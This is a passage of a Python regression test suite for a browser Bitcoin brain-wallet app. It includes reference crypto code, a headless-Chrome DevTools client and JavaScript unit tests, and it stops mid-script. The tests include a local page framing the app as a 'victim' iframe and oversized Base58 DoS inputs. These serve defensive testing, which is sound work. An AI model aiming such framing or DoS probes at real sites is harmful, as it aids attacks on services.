#!/usr/bin/env python3
"""
BitcoinBrainWallet 本地全量回归测试套件（零外部依赖，仅需 Python 3 + macOS jsc + Chrome）

覆盖三大测试层：
  1. 密码学与核心单元测试（JavaScriptCore + 纯 Python 独立 secp256k1/RIPEMD160/BIP173/BIP143 对拍）
  2. 真实 Chrome 浏览器端到端回归测试（CDP 驱动真实 DOM、Canvas 二维码、事件与网络拦截）：
     - 主网 BTC 默认态、脑钱包生成/压缩切换/6 语言 + RTL
     - 主网 BTC 全流程三步闭环（Mock 全部 4 家节点：mempool/blockstream/blockchain/blockchair，严查零测试网请求）
     - 跨网强隔离、异步竞态、高矿工费红条拦截、地址复用提醒、账单私钥不匹配拦截
     - 水龙头测试网全流程（Testnet4 / Mutinynet 真实公网只读 API + CORS 验证 + 完整领币后签名广播闭环）
  3. 离线单文件版 (.html) 真实打包导出 + Chrome file:// 离线运行验证

用法：
  python3 tests/regression.py            # 完整回归（含 Testnet4 / Mutinynet 实时只读 API 验证）
  python3 tests/regression.py --offline  # 纯离线模式（跳过联网的 Testnet4 / Mutinynet 实时探活）
"""

import base64
import functools
import hashlib
import http.server
import json
import os
import re
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
JSC = "/System/Library/Frameworks/JavaScriptCore.framework/Versions/A/Helpers/jsc"
CHROME_CANDIDATES = [
    "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
    "/Applications/Chromium.app/Contents/MacOS/Chromium",
]


def find_chrome():
    for path in CHROME_CANDIDATES:
        if os.path.exists(path):
            return path
    return shutil.which("google-chrome") or shutil.which("chromium")


# =============================================================================
# 独立纯 Python 密码学参考实现（用于与前端 JS 逐字节对拍）
# =============================================================================
SECP_P = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
SECP_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
SECP_GX = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
SECP_GY = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
BECH32_CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
B58_ALPHABET = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"


def point_add(p1, p2):
    if p1 is None:
        return p2
    if p2 is None:
        return p1
    x1, y1 = p1
    x2, y2 = p2
    if x1 == x2 and y1 != y2:
        return None
    if x1 == x2:
        lam = (3 * x1 * x1 * pow(2 * y1, SECP_P - 2, SECP_P)) % SECP_P
    else:
        lam = ((y2 - y1) * pow(x2 - x1, SECP_P - 2, SECP_P)) % SECP_P
    x3 = (lam * lam - x1 - x2) % SECP_P
    y3 = (lam * (x1 - x3) - y1) % SECP_P
    return (x3, y3)


def scalar_mult(k, point=(SECP_GX, SECP_GY)):
    result = None
    addend = point
    while k:
        if k & 1:
            result = point_add(result, addend)
        addend = point_add(addend, addend)
        k >>= 1
    return result


def ripemd160(data):
    try:
        h = hashlib.new("ripemd160")
        h.update(data)
        return h.digest()
    except ValueError:
        pass

    def rol(x, s):
        return ((x << s) | (x >> (32 - s))) & 0xFFFFFFFF

    def f(j, x, y, z):
        if j < 16:
            return x ^ y ^ z
        if j < 32:
            return (x & y) | (~x & z)
        if j < 48:
            return (x | ~y) ^ z
        if j < 64:
            return (x & z) | (y & ~z)
        return x ^ (y | ~z)

    def K(j):
        if j < 16: return 0x00000000
        if j < 32: return 0x5A827999
        if j < 48: return 0x6ED9EBA1
        if j < 64: return 0x8F1BBCDC
        return 0xA953FD4E

    def Kp(j):
        if j < 16: return 0x50A28BE6
        if j < 32: return 0x5C4DD124
        if j < 48: return 0x6D703EF3
        if j < 64: return 0x7A6D76E9
        return 0x00000000

    r = [
        0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15,
        7, 4, 13, 1, 10, 6, 15, 3, 12, 0, 9, 5, 2, 14, 11, 8,
        3, 10, 14, 4, 9, 15, 8, 1, 2, 7, 0, 6, 13, 11, 5, 12,
        1, 9, 11, 10, 0, 8, 12, 4, 13, 3, 7, 15, 14, 5, 6, 2,
        4, 0, 5, 9, 7, 12, 2, 10, 14, 1, 3, 8, 11, 6, 15, 13,
    ]
    rp = [
        5, 14, 7, 0, 9, 2, 11, 4, 13, 6, 15, 8, 1, 10, 3, 12,
        6, 11, 3, 7, 0, 13, 5, 10, 14, 15, 8, 12, 4, 9, 1, 2,
        15, 5, 1, 3, 7, 14, 6, 9, 11, 8, 12, 2, 10, 0, 4, 13,
        8, 6, 4, 1, 3, 11, 15, 0, 5, 12, 2, 13, 9, 7, 10, 14,
        12, 15, 10, 4, 1, 5, 8, 7, 6, 2, 13, 14, 0, 3, 9, 11,
    ]
    s = [
        11, 14, 15, 12, 5, 8, 7, 9, 11, 13, 14, 15, 6, 7, 9, 8,
        7, 6, 8, 13, 11, 9, 7, 15, 7, 12, 15, 9, 11, 7, 13, 12,
        11, 13, 6, 7, 14, 9, 13, 15, 14, 8, 13, 6, 5, 12, 7, 5,
        11, 12, 14, 15, 14, 15, 9, 8, 9, 14, 5, 6, 8, 6, 5, 12,
        9, 15, 5, 11, 6, 8, 13, 12, 5, 12, 13, 14, 11, 8, 5, 6,
    ]
    sp = [
        8, 9, 9, 11, 13, 15, 15, 5, 7, 7, 8, 11, 14, 14, 12, 6,
        9, 13, 15, 7, 12, 8, 9, 11, 7, 7, 12, 7, 6, 15, 13, 11,
        9, 7, 15, 11, 8, 6, 6, 14, 12, 13, 5, 14, 13, 13, 7, 5,
        15, 5, 8, 11, 14, 14, 6, 14, 6, 9, 12, 9, 12, 5, 15, 8,
        8, 5, 12, 9, 12, 5, 14, 6, 8, 13, 6, 5, 15, 13, 11, 11,
    ]
    msg = bytearray(data)
    orig_bits = len(msg) * 8
    msg.append(0x80)
    while (len(msg) % 64) != 56:
        msg.append(0)
    msg += orig_bits.to_bytes(8, "little")
    h0, h1, h2, h3, h4 = 0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476, 0xC3D2E1F0
    for i in range(0, len(msg), 64):
        X = [int.from_bytes(msg[i + 4 * k:i + 4 * k + 4], "little") for k in range(16)]
        A, B, C, D, E = h0, h1, h2, h3, h4
        Ap, Bp, Cp, Dp, Ep = h0, h1, h2, h3, h4
        for j in range(80):
            T = (rol((A + f(j, B, C, D) + X[r[j]] + K(j)) & 0xFFFFFFFF, s[j]) + E) & 0xFFFFFFFF
            A, B, C, D, E = E, T, B, rol(C, 10), D
            Tp = (rol((Ap + f(79 - j, Bp, Cp, Dp) + X[rp[j]] + Kp(j)) & 0xFFFFFFFF, sp[j]) + Ep) & 0xFFFFFFFF
            Ap, Bp, Cp, Dp, Ep = Ep, Tp, Bp, rol(Cp, 10), Dp
        T = (h1 + C + Dp) & 0xFFFFFFFF
        h1 = (h2 + D + Ep) & 0xFFFFFFFF
        h2 = (h3 + E + Ap) & 0xFFFFFFFF
        h3 = (h4 + A + Bp) & 0xFFFFFFFF
        h4 = (h0 + B + Cp) & 0xFFFFFFFF
        h0 = T
    return b"".join(x.to_bytes(4, "little") for x in (h0, h1, h2, h3, h4))


def b58check(payload):
    chk = hashlib.sha256(hashlib.sha256(payload).digest()).digest()[:4]
    data = payload + chk
    num = int.from_bytes(data, "big")
    out = ""
    while num > 0:
        num, rem = divmod(num, 58)
        out = B58_ALPHABET[rem] + out
    pad = 0
    for b in data:
        if b == 0:
            pad += 1
        else:
            break
    return ("1" * pad) + out


def bech32_polymod(values):
    gen = [0x3B6A57B2, 0x26508E6D, 0x1EA119FA, 0x3D4233DD, 0x2A1462B3]
    chk = 1
    for v in values:
        b = chk >> 25
        chk = ((chk & 0x1FFFFFF) << 5) ^ v
        for i in range(5):
            chk ^= gen[i] if ((b >> i) & 1) else 0
    return chk


def bech32_encode(hrp, data, spec="bech32"):
    const = 0x2BC830A3 if spec == "bech32m" else 1
    hrp_exp = [ord(x) >> 5 for x in hrp] + [0] + [ord(x) & 31 for x in hrp]
    polymod = bech32_polymod(hrp_exp + data + [0, 0, 0, 0, 0, 0]) ^ const
    checksum = [(polymod >> 5 * (5 - i)) & 31 for i in range(6)]
    return hrp + "1" + "".join(BECH32_CHARSET[d] for d in data + checksum)


def convertbits(data, frombits, tobits, pad=True):
    acc = 0
    bits = 0
    ret = []
    maxv = (1 << tobits) - 1
    for value in data:
        acc = (acc << frombits) | value
        bits += frombits
        while bits >= tobits:
            bits -= tobits
            ret.append((acc >> bits) & maxv)
    if pad and bits:
        ret.append((acc << (tobits - bits)) & maxv)
    return ret


def py_derive_wallet(passphrase, compressed=True, testnet=False):
    priv = hashlib.sha256(passphrase.encode("utf-8")).digest()
    k = int.from_bytes(priv, "big")
    x, y = scalar_mult(k)
    comp_pub = (b"\x02" if y % 2 == 0 else b"\x03") + x.to_bytes(32, "big")
    uncomp_pub = b"\x04" + x.to_bytes(32, "big") + y.to_bytes(32, "big")

    p2pkh_pub = comp_pub if compressed else uncomp_pub
    p2pkh_hash = ripemd160(hashlib.sha256(p2pkh_pub).digest())
    p2pkh_addr = b58check((b"\x6f" if testnet else b"\x00") + p2pkh_hash)

    segwit_addr = ""
    if compressed:
        sw_hash = ripemd160(hashlib.sha256(comp_pub).digest())
        segwit_addr = bech32_encode("tb" if testnet else "bc", [0] + convertbits(sw_hash, 8, 5, True))

    wif = b58check((b"\xef" if testnet else b"\x80") + priv + (b"\x01" if compressed else b""))
    return {"address": p2pkh_addr, "segwitAddress": segwit_addr, "privateKeyWif": wif}


def py_make_p2tr_address(seed_str, testnet=False):
    k = int.from_bytes(hashlib.sha256(seed_str.encode("utf-8")).digest(), "big") % SECP_N
    x, _ = scalar_mult(k)
    return bech32_encode("tb" if testnet else "bc", [1] + convertbits(x.to_bytes(32, "big"), 8, 5, True), "bech32m")


# =============================================================================
# 零依赖纯 Python WebSocket / Chrome DevTools Protocol (CDP) 客户端
# =============================================================================
class CDPClient:
    def __init__(self, ws_url):
        m = re.match(r"^ws://([^:/]+):(\d+)(/.*)$", ws_url)
        if not m:
            raise ValueError("Unsupported WS URL: " + ws_url)
        host, port, path = m.group(1), int(m.group(2)), m.group(3)
        self.sock = socket.create_connection((host, port), timeout=15)
        key = base64.b64encode(os.urandom(16)).decode("ascii")
        req = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {host}:{port}\r\n"
            "Upgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            f"Sec-WebSocket-Key: {key}\r\n"
            "Sec-WebSocket-Version: 13\r\n\r\n"
        )
        self.sock.sendall(req.encode("ascii"))
        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = self.sock.recv(4096)
            if not chunk:
                raise RuntimeError("WebSocket handshake failed")
            buf += chunk
        if b"101 " not in buf.split(b"\r\n", 1)[0]:
            raise RuntimeError("WebSocket upgrade rejected: " + buf[:200].decode("utf-8", "replace"))
        self._buf = buf.split(b"\r\n\r\n", 1)[1]
        self._msg_id = 0
        self.exceptions = []
        self.console_errors = []

    def _read_exact(self, n):
        while len(self._buf) < n:
            chunk = self.sock.recv(65536)
            if not chunk:
                raise RuntimeError("CDP socket closed")
            self._buf += chunk
        out = self._buf[:n]
        self._buf = self._buf[n:]
        return out

    def _send_frame(self, text):
        payload = text.encode("utf-8")
        mask = os.urandom(4)
        header = bytearray([0x81])
        length = len(payload)
        if length < 126:
            header.append(0x80 | length)
        elif length < 65536:
            header.append(0x80 | 126)
            header += struct.pack("!H", length)
        else:
            header.append(0x80 | 127)
            header += struct.pack("!Q", length)
        masked = bytes(b ^ mask[i & 3] for i, b in enumerate(payload))
        self.sock.sendall(bytes(header) + mask + masked)

    def _recv_frame(self):
        while True:
            b1, b2 = self._read_exact(2)
            opcode = b1 & 0x0F
            masked = (b2 & 0x80) != 0
            length = b2 & 0x7F
            if length == 126:
                length = struct.unpack("!H", self._read_exact(2))[0]
            elif length == 127:
                length = struct.unpack("!Q", self._read_exact(8))[0]
            mask = self._read_exact(4) if masked else None
            payload = self._read_exact(length)
            if mask:
                payload = bytes(b ^ mask[i & 3] for i, b in enumerate(payload))
            if opcode == 0x8:
                raise RuntimeError("CDP WebSocket closed by browser")
            if opcode == 0x9:  # ping -> pong
                continue
            if opcode in (0x1, 0x0):
                return payload.decode("utf-8")

    def call(self, method, params=None):
        self._msg_id += 1
        req_id = self._msg_id
        self._send_frame(json.dumps({"id": req_id, "method": method, "params": params or {}}))
        while True:
            msg = json.loads(self._recv_frame())
            if msg.get("id") == req_id:
                if "error" in msg:
                    raise RuntimeError(f"CDP {method} error: {msg['error']}")
                return msg.get("result", {})
            ev_method = msg.get("method")
            ev_params = msg.get("params", {})
            if ev_method == "Runtime.exceptionThrown":
                self.exceptions.append(ev_params)
            elif ev_method == "Runtime.consoleAPICalled" and ev_params.get("type") == "error":
                self.console_errors.append(ev_params)

    def eval(self, expression, await_promise=True):
        res = self.call("Runtime.evaluate", {
            "expression": expression,
            "returnByValue": True,
            "awaitPromise": await_promise,
        })
        if "exceptionDetails" in res:
            raise RuntimeError("JS evaluation error: " + json.dumps(res["exceptionDetails"], ensure_ascii=False))
        return res.get("result", {}).get("value")

    def navigate(self, url, wait_ready=True):
        self.call("Page.navigate", {"url": url})
        if wait_ready:
            deadline = time.time() + 15
            while time.time() < deadline:
                state = self.eval("document.readyState", await_promise=False)
                has_bw = self.eval("!!(window.BrainWallet && window.TxUI && window.I18n)", await_promise=False)
                if state == "complete" and has_bw:
                    time.sleep(0.15)
                    return
                time.sleep(0.1)
            raise RuntimeError("Timed out waiting for page load: " + url)

    def close(self):
        try:
            self.sock.close()
        except Exception:
            pass


class LocalHTTPServer:
    def __init__(self, directory):
        self.requests = []
        server_ref = self

        class QuietHandler(http.server.SimpleHTTPRequestHandler):
            def do_GET(self):
                server_ref.requests.append(self.path)
                if self.path == "/__test_frame_host.html":
                    body = b'<!DOCTYPE html><html><body><iframe id="victim" src="/index.html"></iframe></body></html>'
                    self.send_response(200)
                    self.send_header("Content-Type", "text/html; charset=utf-8")
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)
                    return
                return super().do_GET()

            def log_message(self, fmt, *args):
                pass

        handler = functools.partial(QuietHandler, directory=directory)
        self.httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
        self.port = self.httpd.server_address[1]
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)

    def start(self):
        self.thread.start()
        return f"http://127.0.0.1:{self.port}"

    def stop(self):
        self.httpd.shutdown()
        self.httpd.server_close()


class ChromeSession:
    def __init__(self, chrome_bin):
        self.chrome_bin = chrome_bin
        self.user_data = tempfile.mkdtemp(prefix="bbw_chrome_")
        self.proc = None
        self.cdp = None

    def __enter__(self):
        s = socket.socket()
        s.bind(("127.0.0.1", 0))
        debug_port = s.getsockname()[1]
        s.close()

        self.proc = subprocess.Popen(
            [
                self.chrome_bin,
                "--headless=new",
                "--disable-gpu",
                "--no-first-run",
                "--no-default-browser-check",
                f"--remote-debugging-port={debug_port}",
                f"--user-data-dir={self.user_data}",
                "about:blank",
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )

        deadline = time.time() + 15
        ws_url = None
        while time.time() < deadline:
            try:
                with urllib.request.urlopen(f"http://127.0.0.1:{debug_port}/json", timeout=2) as resp:
                    targets = json.loads(resp.read().decode("utf-8"))
                    for t in targets:
                        if t.get("type") == "page" and t.get("webSocketDebuggerUrl"):
                            ws_url = t["webSocketDebuggerUrl"]
                            break
                    if ws_url:
                        break
            except Exception:
                time.sleep(0.15)
        if not ws_url:
            raise RuntimeError("Failed to connect to headless Chrome CDP")

        self.cdp = CDPClient(ws_url)
        self.cdp.call("Page.enable")
        self.cdp.call("Runtime.enable")
        return self.cdp

    def __exit__(self, exc_type, exc_val, exc_tb):
        if self.cdp:
            self.cdp.close()
        if self.proc:
            self.proc.terminate()
            try:
                self.proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self.proc.kill()
        shutil.rmtree(self.user_data, ignore_errors=True)


# =============================================================================
# 辅助：动态发现 Testnet4 / Mutinynet 链上真实 tb1q 有余额地址（仅只读 API）
# =============================================================================
def discover_live_testnet_p2wpkh(api_base):
    """从最近区块中查找一个当前存在真实 UTXO 的 tb1q (P2WPKH) 地址，供步骤 ① 实盘 CORS 回归测试。"""
    req = urllib.request.Request(api_base + "/blocks", headers={"User-Agent": "BitAddressTest/1.0"})
    with urllib.request.urlopen(req, timeout=5) as r:
        blocks = json.loads(r.read().decode("utf-8"))
    checked = 0
    for blk in blocks[:5]:
        bhash = blk["id"]
        treq = urllib.request.Request(f"{api_base}/block/{bhash}/txs/0", headers={"User-Agent": "BitAddressTest/1.0"})
        with urllib.request.urlopen(treq, timeout=5) as tr:
            txs = json.loads(tr.read().decode("utf-8"))
        for tx in txs[:6]:
            for vout in tx.get("vout", []):
                addr = vout.get("scriptpubkey_address", "")
                if vout.get("scriptpubkey_type") == "v0_p2wpkh" and addr.startswith("tb1q"):
                    checked += 1
                    ureq = urllib.request.Request(f"{api_base}/address/{addr}/utxo", headers={"User-Agent": "BitAddressTest/1.0"})
                    with urllib.request.urlopen(ureq, timeout=5) as ur:
                        utxos = json.loads(ur.read().decode("utf-8"))
                    if isinstance(utxos, list) and len(utxos) > 0:
                        return {"address": addr, "utxoCount": len(utxos)}
                    if checked >= 3:
                        return {"address": addr, "utxoCount": 0}
    return None


# =============================================================================
# 测试层 1：JSC 密码学与核心模块对拍 + i18n 完整性检查
# =============================================================================
def run_layer1_crypto_and_i18n():
    print("\n=== [Layer 1] 密码学、i18n 与核心单元测试 (JSC + Python 独立对拍) ===")
    if not os.path.exists(JSC):
        raise RuntimeError("Missing macOS jsc binary: " + JSC)

    with open(os.path.join(ROOT, "index.html"), "r", encoding="utf-8") as f:
        html = f.read()

    scripts = re.findall(r'<script\s+src="([^"]+)"', html)
    assert len(scripts) == 27, f"Expected 27 scripts (19 lib + 8 js), got {len(scripts)}"
    data_i18n_keys = sorted(set(re.findall(r'data-i18n="([^"]+)"', html)))
    data_ph_keys = sorted(set(re.findall(r'data-i18n-placeholder="([^"]+)"', html)))

    passphrases = [
        "correct horse battery staple",
        "比特币脑钱包离线回归测试2026!@#",
        "Satoshi Nakamoto 2009-01-03 Genesis Block",
    ]
    expected_wallets = {}
    for pp in passphrases:
        expected_wallets[pp] = {
            "mainComp": py_derive_wallet(pp, True, False),
            "mainUncomp": py_derive_wallet(pp, False, False),
            "testComp": py_derive_wallet(pp, True, True),
            "testUncomp": py_derive_wallet(pp, False, True),
        }

    load_stmts = "\n".join(f'load("{ROOT}/{s}");' for s in scripts)
    js_script = r"""
var jscPrint = print;
var window = this;
var navigator = { userAgent: "RegJSC", appName: "RegJSC", plugins: [], mimeTypes: [] };
var screen = { width: 1920, height: 1080, colorDepth: 24 };
var history = { length: 1 };
window.screen = screen; window.history = history;
window.location = { protocol: "file:", search: "" };
window.alert = function () {}; window.print = function () {};
var document = {
    readyState: "loading", title: "",
    documentElement: { setAttribute: function () {}, getAttribute: function () { return null; } },
    body: { classList: { add: function(){}, remove: function(){} } },
    getElementById: function () { return null; },
    querySelectorAll: function () { return []; },
    addEventListener: function () {}
};
""" + load_stmts + "\nvar PASSPHRASES = " + json.dumps(passphrases, ensure_ascii=False) + r""";
var HTML_I18N_KEYS = """ + json.dumps(data_i18n_keys) + r""";
var HTML_PH_KEYS = """ + json.dumps(data_ph_keys) + r""";

var out = { wallets: {}, i18nErrors: [], cryptoChecks: {} };

// 1. BrainWallet 4 模式派生 + KeyPool 清空校验
for (var i = 0; i < PASSPHRASES.length; i++) {
    var pp = PASSPHRASES[i];
    Bitcoin.Address.networkVersion = 0x00; Bitcoin.ECKey.privateKeyPrefix = 0x80;
    var mc = BrainWallet.deriveWallet(pp, true);
    var mu = BrainWallet.deriveWallet(pp, false);
    Bitcoin.Address.networkVersion = 0x6F; Bitcoin.ECKey.privateKeyPrefix = 0xEF;
    var tc = BrainWallet.deriveWallet(pp, true);
    var tu = BrainWallet.deriveWallet(pp, false);
    out.wallets[pp] = { mainComp: mc, mainUncomp: mu, testComp: tc, testUncomp: tu };
}
out.cryptoChecks.keyPoolEmpty = (Bitcoin.KeyPool.length() === 0);

// 2. i18n 6 语言键集合严格一致 + 覆盖 HTML 所有声明键
var langs = ["zh", "en", "fr", "ru", "es", "ar"];
var zhKeys = Object.keys(I18n.languages.zh.strings).sort();
for (var l = 0; l < langs.length; l++) {
    var code = langs[l];
    var keys = Object.keys(I18n.languages[code].strings).sort();
    if (JSON.stringify(keys) !== JSON.stringify(zhKeys)) {
        out.i18nErrors.push("Key set mismatch for " + code);
    }
    for (var k = 0; k < HTML_I18N_KEYS.length; k++) {
        if (!I18n.languages[code].strings[HTML_I18N_KEYS[k]]) {
            out.i18nErrors.push("Missing data-i18n key " + HTML_I18N_KEYS[k] + " in " + code);
        }
    }
    for (var p = 0; p < HTML_PH_KEYS.length; p++) {
        if (!I18n.languages[code].strings[HTML_PH_KEYS[p]]) {
            out.i18nErrors.push("Missing placeholder key " + HTML_PH_KEYS[p] + " in " + code);
        }
    }
}
out.cryptoChecks.i18nKeyCount = zhKeys.length;

// 3. 熵值模型边界检查
var eWeak = PassphraseEntropy.analyze("aaaaaaaaaaaaaaa");
var eCommon = PassphraseEntropy.analyze("correct horse battery staple");
var eStrong = PassphraseEntropy.analyze("K9#mP2$vL8@qR4!xN7^zB3&wF6*dJ5");
var eMax = PassphraseEntropy.analyze("A1!b2@C3#d4$E5%f6^G7&h8*I9(j0)K1-l2=M3+n4_O5~p6`Q7");
out.cryptoChecks.entropyOk = (
    eWeak.level === "critical" &&
    eCommon.flags.hasCommonPattern === true &&
    eStrong.bits >= 128 &&
    eMax.bits === 256 && eMax.capped === true
);

// 4. 离线交易签名（主网 SegWit + Legacy 混合输入 + Taproot 输出）与低 S / 确定性校验
Bitcoin.Address.networkVersion = 0x00; Bitcoin.ECKey.privateKeyPrefix = 0x80;
var w1 = out.wallets[PASSPHRASES[0]].mainComp;
var w2 = out.wallets[PASSPHRASES[1]].mainComp;
var tx1 = TxSigner.signTransaction({
    wif: w1.privateKeyWif,
    isTestnet: false,
    inputs: [
        { txid: "aa".repeat(32), vout: 0, valueSats: 60000, scriptType: "p2wpkh" },
        { txid: "bb".repeat(32), vout: 1, valueSats: 40000, scriptType: "p2pkh" }
    ],
    outputs: [
        { address: w2.segwitAddress, valueSats: 50000 },
        { address: w2.address, valueSats: 48500 }
    ],
    rbf: true
});
var tx1Repeat = TxSigner.signTransaction({
    wif: w1.privateKeyWif,
    isTestnet: false,
    inputs: [
        { txid: "aa".repeat(32), vout: 0, valueSats: 60000, scriptType: "p2wpkh" },
        { txid: "bb".repeat(32), vout: 1, valueSats: 40000, scriptType: "p2pkh" }
    ],
    outputs: [
        { address: w2.segwitAddress, valueSats: 50000 },
        { address: w2.address, valueSats: 48500 }
    ],
    rbf: true
});
var insp = TxSigner.inspectRawTx(tx1.rawHex, false);
var humanTx = TxSigner.decodeRawTxToHumanJson(tx1.rawHex, false);
out.cryptoChecks.rfc6979Deterministic = (tx1.rawHex === tx1Repeat.rawHex);
out.cryptoChecks.inspectOutputsMatch = (
    insp.txid === tx1.txid &&
    insp.inputCount === 2 &&
    insp.outputCount === 2 &&
    insp.outputs[0].address === w2.segwitAddress &&
    insp.outputs[0].valueSats === 50000 &&
    insp.outputs[1].address === w2.address &&
    insp.outputs[1].valueSats === 48500
);
out.cryptoChecks.decodeRawTxHumanJsonOk = (
    humanTx.txid === tx1.txid &&
    humanTx.wtxid === tx1.wtxid &&
    humanTx.version === 2 &&
    humanTx.network === "mainnet" &&
    humanTx.isSegWit === true &&
    humanTx.inputs.length === 2 &&
    humanTx.inputs[0].txid === "aa".repeat(32) &&
    humanTx.inputs[0].vout === 0 &&
    humanTx.inputs[0].scriptSig === "" &&
    /^<signature placeholder: \d+ bytes>$/.test(humanTx.inputs[0].witness[0]) &&
    humanTx.inputs[0].witness[1] === "<public key: 33 bytes>" &&
    humanTx.inputs[0].rbf === true &&
    humanTx.inputs[1].txid === "bb".repeat(32) &&
    humanTx.inputs[1].vout === 1 &&
    /^<signature placeholder: \d+ bytes>$/.test(humanTx.inputs[1].scriptSig) &&
    humanTx.outputs.length === 2 &&
    humanTx.outputs[0].address === w2.segwitAddress &&
    humanTx.outputs[0].valueBtc === "0.0005" &&
    humanTx.outputs[1].address === w2.address &&
    humanTx.outputs[1].valueSats === 48500 &&
    humanTx.totalOutputSats === 98500
);

// 5. 拒绝未知未来见证版本 v2 & 拒绝非法 v1 长度
var v2 = Bech32.encodeSegWitAddress("bc", 2, Crypto.util.hexToBytes("751e76e8199196d454941c45d1b3a323f1433bd6"));
var v2Rejected = false;
try { TxSigner.addressToScriptPubKey(v2, false); } catch (e) { v2Rejected = (e.code === "ADDRESS_INVALID"); }
out.cryptoChecks.v2Rejected = v2Rejected;
var v1BadLenRejected = false;
try { Bech32.encodeSegWitAddress("bc", 1, new Array(20).fill(1)); } catch (e) { v1BadLenRejected = true; }
out.cryptoChecks.v1BadLenRejected = v1BadLenRejected;

// 6. 安全加固专项单测：欧洲逗号金额、Base58/熵 DoS、inspectWif 不泄漏私钥、账单脚本错配、非最小 VarInt
out.cryptoChecks.commaAmountsSafe = (
    TxSigner.parseAmountToSats("0,01", "btc") === null &&
    TxSigner.parseAmountToSats("0,001", "btc") === null &&
    TxSigner.parseAmountToSats("1,5", "btc") === null &&
    TxSigner.parseAmountToSats("1,000.5", "btc") === null &&
    TxSigner.parseAmountToSats("0,001", "sat") === null &&
    TxSigner.parseAmountToSats("100,000", "sat") === 100000 &&
    TxSigner.parseAmountToSats("0.01", "btc") === 1000000
);

var tDos0 = Date.now();
var hugeB58 = "1".repeat(20000);
var dosWifRej = false, dosAddrRej = false;
try { TxSigner.parseWif(hugeB58, false); } catch (e) { dosWifRej = (e.code === "WIF_INVALID"); }
try { TxSigner.addressToScriptPubKey(hugeB58, false); } catch (e) { dosAddrRej = (e.code === "ADDRESS_INVALID"); }
var entHuge = PassphraseEntropy.analyze("ab".repeat(10000));
out.cryptoChecks.dosGuardsFast = (dosWifRej && dosAddrRej && entHuge.length === 20000 && (Date.now() - tDos0) < 500);

var pubOnlyWif = TxSigner.inspectWif(w1.privateKeyWif, false);
out.cryptoChecks.inspectWifNoSecrets = (
    pubOnlyWif.p2wpkhAddress === w1.segwitAddress &&
    pubOnlyWif.privBytes === undefined &&
    pubOnlyWif.privBigInt === undefined &&
    pubOnlyWif.wif === undefined
);

var scriptMismatchRej = false;
try {
    TxSigner.parseUnsignedBill(JSON.stringify({
        v: 1, t: "bbw-tx", net: "main", from: w1.segwitAddress,
        "in": [{ txid: "aa".repeat(32), vout: 0, sats: 100000, type: "p2pkh" }],
        out: [{ addr: w2.segwitAddress, sats: 99000 }]
    }), false);
} catch (e) { scriptMismatchRej = (e.code === "BILL_SCRIPT_MISMATCH"); }
out.cryptoChecks.billScriptMismatchRejected = scriptMismatchRej;

var tooManyIns = [], tooManyOuts = [];
for (var bi = 0; bi < 201; bi++) {
    var bHex = bi.toString(16);
    while (bHex.length < 64) bHex = "0" + bHex;
    tooManyIns.push({ txid: bHex, vout: 0, valueSats: 1000, scriptType: "p2wpkh" });
    tooManyOuts.push({ address: w2.segwitAddress, valueSats: 1000 });
}
var createTooManyInCode = "", createTooManyInDetail = "";
try {
    TxSigner.createUnsignedBill({ isTestnet: false, chain: "mainnet", fromAddress: w1.segwitAddress, inputs: tooManyIns, outputs: [{ address: w2.segwitAddress, valueSats: 100000 }] });
} catch (e) { createTooManyInCode = e.code; createTooManyInDetail = e.detail; }
var createTooManyOutCode = "", createTooManyOutDetail = "";
try {
    TxSigner.createUnsignedBill({ isTestnet: false, chain: "mainnet", fromAddress: w1.segwitAddress, inputs: [{ txid: "aa".repeat(32), vout: 0, valueSats: 500000, scriptType: "p2wpkh" }], outputs: tooManyOuts });
} catch (e) { createTooManyOutCode = e.code; createTooManyOutDetail = e.detail; }
var parseTooManyInCode = "", parseTooManyOutCode = "";
try {
    TxSigner.parseUnsignedBill(JSON.stringify({
        v: 1, t: "bbw-tx", net: "main", chain: "mainnet", from: w1.segwitAddress,
        "in": tooManyIns.map(function (x) { return { txid: x.txid, vout: x.vout, sats: x.valueSats, type: x.scriptType }; }),
        out: [{ addr: w2.segwitAddress, sats: 100000 }]
    }), false, "mainnet");
} catch (e) { parseTooManyInCode = e.code; }
try {
    TxSigner.parseUnsignedBill(JSON.stringify({
        v: 1, t: "bbw-tx", net: "main", chain: "mainnet", from: w1.segwitAddress,
        "in": [{ txid: "aa".repeat(32), vout: 0, sats: 500000, type: "p2wpkh" }],
        out: tooManyOuts.map(function (x) { return { addr: x.address, sats: x.valueSats }; })
    }), false, "mainnet");
} catch (e) { parseTooManyOutCode = e.code; }
out.cryptoChecks.billLimitsDedicatedCodesOk = (
    TxSigner.MAX_BILL_INPUTS === 200 &&
    TxSigner.MAX_BILL_OUTPUTS === 200 &&
    createTooManyInCode === "BILL_TOO_MANY_INPUTS" && createTooManyInDetail === "201" &&
    createTooManyOutCode === "BILL_TOO_MANY_OUTPUTS" && createTooManyOutDetail === "201" &&
    parseTooManyInCode === "BILL_TOO_MANY_INPUTS" &&
    parseTooManyOutCode === "BILL_TOO_MANY_OUTPUTS"
);

var tooLargeCode = "", unkChainMainCode = "", unkChainTestCode = "", netChainMainCode = "";
